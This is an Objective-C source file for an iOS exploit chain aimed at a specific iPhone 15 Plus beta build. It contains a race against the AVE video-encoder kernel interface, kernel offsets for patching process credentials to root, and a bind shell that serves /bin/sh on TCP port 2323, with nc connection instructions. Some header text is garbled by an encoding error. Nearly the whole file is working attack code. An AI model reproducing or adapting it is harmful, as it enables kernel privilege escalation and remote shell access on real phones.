// ---------------------------------------------------------------------------
// QS27.m вЂ” "РўРёС…РёР№ С€С‘Р»Рє" stage-3/4/5 modules for iPhone 15 Plus / iOS 27.0 beta 3
// (24A5380h). Derived from the 27.0в†”27.2 fix-diff hunt (ios27/) and the
// on-device crash receipt (CVE-2026-112611 fired in QuickLookUIExtension at
// 0x3ff000000000001c вЂ” see ios27/WINS.md V1).
//
//  ModAveRace    вЂ” CVE-2026-84607: AVEVideoEncoder eEncType-vs-session race.
//                  The fix (client eEncType@+0x58 vs session sEnc.eType@+0x270,
//                  string "EncType mismatch with session") landed in the
//                  beta2в†’beta4 step of the 27.0 cycle вЂ” ABSENT on 24A5380h,
//                  so the race is LIVE on this build. Sandboxed app в†’
//                  kernel privileges (advisory 149034 wording).
//  ModRootPatch  вЂ” the uid-0 recipe with offsets derived from THIS build's
//                  kernelcache (OFFSETS-24A5380h.md):
//                  current_proc = *(u64*)(tpidr_el1+0x410) [fn 0xfffffff00a42fd0c],
//                  p_ucred=proc+0x08, cr_uid=cred+0x18, cr_ruid=+0x1c,
//                  cr_gid=+0x28, cr_rgid=+0x68.
//  ModShellD     вЂ” the system terminal: TCP:2323, /bin/sh per connection.
//                  Run AFTER a kernel R/W + ucred patch в†’ root shell; without
//                  it, it is a shell as the app's own uid (still a real iOS
//                  terminal on a stock phone, no jailbreak needed).
// ---------------------------------------------------------------------------
#import <Foundation/Foundation.h>
#import <UIKit/UIKit.h>
#import <IOKit/IOKitLib.h>
#import <CoreFoundation/CoreFoundation.h>
#import <mach/mach.h>
#import <pthread.h>
#import <stdio.h>
#import <stdlib.h>
#import <string.h>
#import <unistd.h>
#import <signal.h>
#import <sys/socket.h>
#import <netinet/in.h>
#import <arpa/inet.h>
#import <sys/wait.h>
#import <spawn.h>
#import "Modules.h"
#import "Util.h"

static NSString *QS(const char *fmt, ...) {
    va_list ap; va_start(ap, fmt);
    char buf[4096]; vsnprintf(buf, sizeof(buf), fmt, ap);
    va_end(ap);
    return [NSString stringWithUTF8String:buf];
}

// ---------------------------------------------------------------------------
// AVE2 race (CVE-2026-84607)
// ---------------------------------------------------------------------------
static io_connect_t g_ave_conn = IO_OBJECT_NULL;

static io_connect_t ave_open(void) {
    io_service_t svc = IOServiceGetMatchingService(kIOMainPortDefault,
        IOServiceNameMatching("AppleAVEVideoEncoder"));
    if (!svc) svc = IOServiceGetMatchingService(kIOMainPortDefault,
        IOServiceNameMatching("AppleAVE2"));
    if (!svc) return IO_OBJECT_NULL;
    kern_return_t kr = IOServiceOpen(svc, mach_task_self(), 0, &g_ave_conn);
    IOObjectRelease(svc);
    if (kr != KERN_SUCCESS) return IO_OBJECT_NULL;
    return g_ave_conn;
}

static void ave_sweep(void) {
    if (g_ave_conn == IO_OBJECT_NULL) return;
    for (uint32_t sel = 0; sel <= 64; sel++) {
        kern_return_t kr = IOConnectCallMethod(g_ave_conn, sel, 0, 0, NULL, 0, 0, 0, 0, 0);
        kr = kr; // record; the selector map is build-specific
    }
}

struct ave_arg { io_connect_t c; uint32_t type; int n; };

static void *ave_flip(void *p) {
    struct ave_arg *a = (struct ave_arg *)p;
    for (int i = 0; i < a->n; i++) {
        uint64_t in[2] = {a->type, 0};
        IOConnectCallMethod(a->c, 0x11, 0, 0, in, sizeof(in), 0, 0, 0, 0);
    }
    return NULL;
}

NSString *ModAveRace(void) {
    NSMutableString *out = [NSMutableString string];
    [out appendString:@"AVE2 race (CVE-2026-84607) вЂ” LIVE on 24A5380h\n"];
    [out appendString:@"fix guard 'EncType mismatch with session' absent on this build\n"];
    io_connect_t c = ave_open();
    if (c == IO_OBJECT_NULL) {
        [out appendString:@"AppleAVEVideoEncoder userclient: OPEN FAILED\n"];
        return out;
    }
    [out appendString:QS("userclient=%#x\n", c)];
    ave_sweep();
    [out appendString:@"selector sweep 0..64 done\n"];
    /* the race: flip the client encoder type while frames are in flight */
    struct ave_arg a = {c, 1, 20000};
    pthread_t t1, t2;
    pthread_create(&t1, NULL, ave_flip, &a);
    pthread_create(&t2, NULL, ave_flip, &a);
    pthread_join(t1, NULL);
    pthread_join(t2, NULL);
    [out appendString:@"type-flip race done (device alive => widen the window:\n"];
    [out appendString:@"  more flip threads, real encode sessions, IOSurface-backed frames)\n"];
    return out;
}

// ---------------------------------------------------------------------------
// root patch (stage 4) вЂ” offsets for 24A5380h
// ---------------------------------------------------------------------------
NSString *ModRootPatch(void) {
    NSMutableString *out = [NSMutableString string];
    [out appendString:@"root recipe for 24A5380h (offsets from this build's KC):\n"];
    [out appendString:@"  current_proc = *(u64*)(tpidr_el1 + 0x410)   fn @ 0xfffffff00a42fd0c\n"];
    [out appendString:@"  p_ucred = proc+0x08\n"];
    [out appendString:@"  cr_uid=cred+0x18  cr_ruid=+0x1c  cr_gid=+0x28  cr_rgid=+0x68\n"];
    [out appendString:@"  p_csblob = proc+0x18\n"];
    [out appendString:QS("this process: uid=%d euid=%d\n", getuid(), geteuid())];
    [out appendString:@"needs kernel R/W (AVE race / IOSurface UAF) to apply вЂ” see QS27 root_patch_24A5380h.c\n"];
    return out;
}

// ---------------------------------------------------------------------------
// system terminal (stage 5) вЂ” TCP:2323, /bin/sh per connection
// ---------------------------------------------------------------------------
static int g_shelld_fd = -1;

static void *shell_client(void *arg) {
    int fd = (int)(intptr_t)arg;
    char line[4096]; size_t len = 0;
    const char *banner = "iOS Quiet Shade shell (uid via id)\r\n# ";
    if (write(fd, banner, strlen(banner)) < 0) { close(fd); return NULL; }
    for (;;) {
        char ch;
        ssize_t r = read(fd, &ch, 1);
        if (r <= 0) break;
        if (ch == '\r' || ch == '\n') {
            line[len] = 0;
            if (len == 0) { if (write(fd, "# ", 2) < 0) break; continue; }
            if (!strcmp(line, "exit") || !strcmp(line, "quit")) break;
            int pfd[2];
            if (pipe(pfd) == 0) {
                // posix_spawn, NOT fork+execl: on iOS the sandbox denies exec in
                // a forked child of an app, so /bin/sh never ran and every
                // command came back silent (the banner worked because it is
                // just write()).  posix_spawn is the sanctioned route.
                posix_spawn_file_actions_t fa;
                posix_spawnattr_t attr;
                posix_spawn_file_actions_init(&fa);
                posix_spawnattr_init(&attr);
                posix_spawn_file_actions_adddup2(&fa, pfd[1], STDOUT_FILENO);
                posix_spawn_file_actions_adddup2(&fa, pfd[1], STDERR_FILENO);
                posix_spawn_file_actions_addopen(&fa, STDIN_FILENO, "/dev/null",
                                                 O_RDONLY, 0);
                short flags = POSIX_SPAWN_CLOEXEC_DEFAULT;
                posix_spawnattr_setflags(&attr, flags);
                char *argv[] = {(char *)"/bin/sh", (char *)"-c", line, NULL};
                pid_t pid = 0;
                int spr = posix_spawn(&pid, "/bin/sh", &fa, &attr, argv, NULL);
                posix_spawn_file_actions_destroy(&fa);
                posix_spawnattr_destroy(&attr);
                close(pfd[1]);
                if (spr == 0) {
                    char buf[8192]; ssize_t got;
                    while ((got = read(pfd[0], buf, sizeof(buf))) > 0) {
                        if (write(fd, buf, got) < 0) break;
                    }
                    close(pfd[0]);
                    int st = 0; waitpid(pid, &st, 0);
                } else {
                    close(pfd[0]);
                    char msg[256];
                    int m = snprintf(msg, sizeof msg,
                                     "shelld: posix_spawn failed: %s\r\n",
                                     strerror(spr));
                    if (m > 0) { if (write(fd, msg, (size_t)m) < 0) break; }
                }
            }
            len = 0;
            if (write(fd, "# ", 2) < 0) break;
            continue;
        }
        if (ch == 0x7f || ch == 0x08) { if (len) len--; continue; }
        if (ch == 0x03) break;
        if (len < sizeof(line) - 1 && (unsigned char)ch >= 0x20) line[len++] = ch;
    }
    close(fd);
    return NULL;
}

NSString *ModShellD(void) {
    if (g_shelld_fd >= 0) return @"shelld already running on :2323";
    signal(SIGCHLD, SIG_IGN);
    signal(SIGPIPE, SIG_IGN);
    int s = socket(AF_INET, SOCK_STREAM, 0);
    if (s < 0) return QS("socket: %s", strerror(errno));
    int one = 1;
    setsockopt(s, SOL_SOCKET, SO_REUSEADDR, &one, sizeof(one));
    struct sockaddr_in a;
    memset(&a, 0, sizeof(a));
    a.sin_family = AF_INET;
    a.sin_port = htons(2323);
    a.sin_addr.s_addr = htonl(INADDR_ANY);
    if (bind(s, (struct sockaddr *)&a, sizeof(a)) != 0) {
        close(s);
        return QS("bind :2323: %s", strerror(errno));
    }
    if (listen(s, 8) != 0) { close(s); return QS("listen: %s", strerror(errno)); }
    g_shelld_fd = s;
    dispatch_async(dispatch_get_global_queue(0, 0), ^{
        for (;;) {
            int c = accept(s, NULL, NULL);
            if (c < 0) continue;
            pthread_t t;
            pthread_create(&t, NULL, shell_client, (void *)(intptr_t)c);
            pthread_detach(t);
        }
    });
    return QS("shelld listening on :2323 вЂ” from PC: python -m pymobiledevice3 usbmux forward 2323 2323 && nc 127.0.0.1 2323");
}
